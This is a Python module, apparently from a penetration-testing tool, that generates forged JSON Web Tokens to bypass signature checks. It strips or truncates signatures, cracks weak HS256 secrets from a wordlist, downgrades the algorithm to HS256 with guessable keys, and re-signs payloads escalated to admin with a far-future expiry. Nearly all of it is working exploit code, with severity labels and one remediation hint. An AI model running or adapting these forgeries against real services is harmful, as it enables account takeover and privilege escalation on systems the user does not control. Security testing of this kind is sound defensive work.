"""JWT signature attacks: empty, missing, truncated, cross-token, and
weak-secret HS256 dictionary crack + re-sign with escalated payload.
"""
from __future__ import annotations

from commonkit.jwt_util import JWT, encode_jwt, sign_hs, brute_hs256, _b64url_encode
from commonkit.wordlists import JWT_WEAK_SECRETS
from wraith.mutations import TokenVariant


def build(jwt: JWT, extra_secrets: list[str] | None = None) -> list[TokenVariant]:
    variants = []

    # Empty signature: header.payload.
    variants.append(TokenVariant(
        module="jwt_signature", name="empty_signature",
        description="Send header.payload with an empty third segment. Broken validators accept when they check b64 decode without verifying.",
        token=f"{jwt.raw.rsplit('.', 1)[0]}.",
        severity_hint="CRITICAL",
    ))

    # No signature segment at all (2-part JWT)
    variants.append(TokenVariant(
        module="jwt_signature", name="missing_segment",
        description="Send just header.payload with no third segment.",
        token=jwt.raw.rsplit(".", 1)[0],
        severity_hint="HIGH",
    ))

    # Truncated signature (half length)
    if jwt.signature:
        half = _b64url_encode(jwt.signature[: len(jwt.signature) // 2])
        head, payload, _ = jwt.raw.split(".")
        variants.append(TokenVariant(
            module="jwt_signature", name="truncated_signature",
            description="Truncate the signature to half its length. HMAC libraries that compare only the shorter length pass it.",
            token=f"{head}.{payload}.{half}",
            severity_hint="HIGH",
        ))

    # HS256 weak-secret brute + re-sign
    wordlist = list(JWT_WEAK_SECRETS) + list(extra_secrets or [])
    if jwt.alg.startswith("HS"):
        cracked = brute_hs256(jwt.raw, wordlist)
        if cracked:
            escalated = _escalate(dict(jwt.payload))
            variants.append(TokenVariant(
                module="jwt_signature", name="weak_secret_reforge",
                description=(f"HS256 secret cracked via dictionary: '{cracked}'. "
                             "Re-signed with escalated payload."),
                token=sign_hs(dict(jwt.header), escalated, cracked),
                severity_hint="CRITICAL",
                remediation="Use a random 256+ bit secret; rotate on discovery; never ship framework defaults.",
            ))
        else:
            # Still emit a probe variant: token with escalated payload + garbage sig
            escalated = _escalate(dict(jwt.payload))
            variants.append(TokenVariant(
                module="jwt_signature", name="garbage_sig_escalated",
                description="Escalated payload with random signature; catches non-verifying validators.",
                token=sign_hs(dict(jwt.header), escalated, "wraith-garbage"),
                severity_hint="MEDIUM",
            ))
    else:
        # Non-HS: still try re-signing with weak keys
        escalated = _escalate(dict(jwt.payload))
        for secret in ("secret", ""):
            variants.append(TokenVariant(
                module="jwt_signature", name=f"hs256_downgrade_{secret or 'empty'}",
                description=f"Downgrade to HS256 and sign with '{secret or '<empty>'}' as secret.",
                token=sign_hs({**jwt.header, "alg": "HS256"}, escalated, secret),
                severity_hint="HIGH",
            ))

    return variants


def _escalate(payload: dict) -> dict:
    escalated = dict(payload)
    escalated["role"] = "admin"
    escalated["isAdmin"] = True
    escalated["exp"] = 9999999999
    return escalated
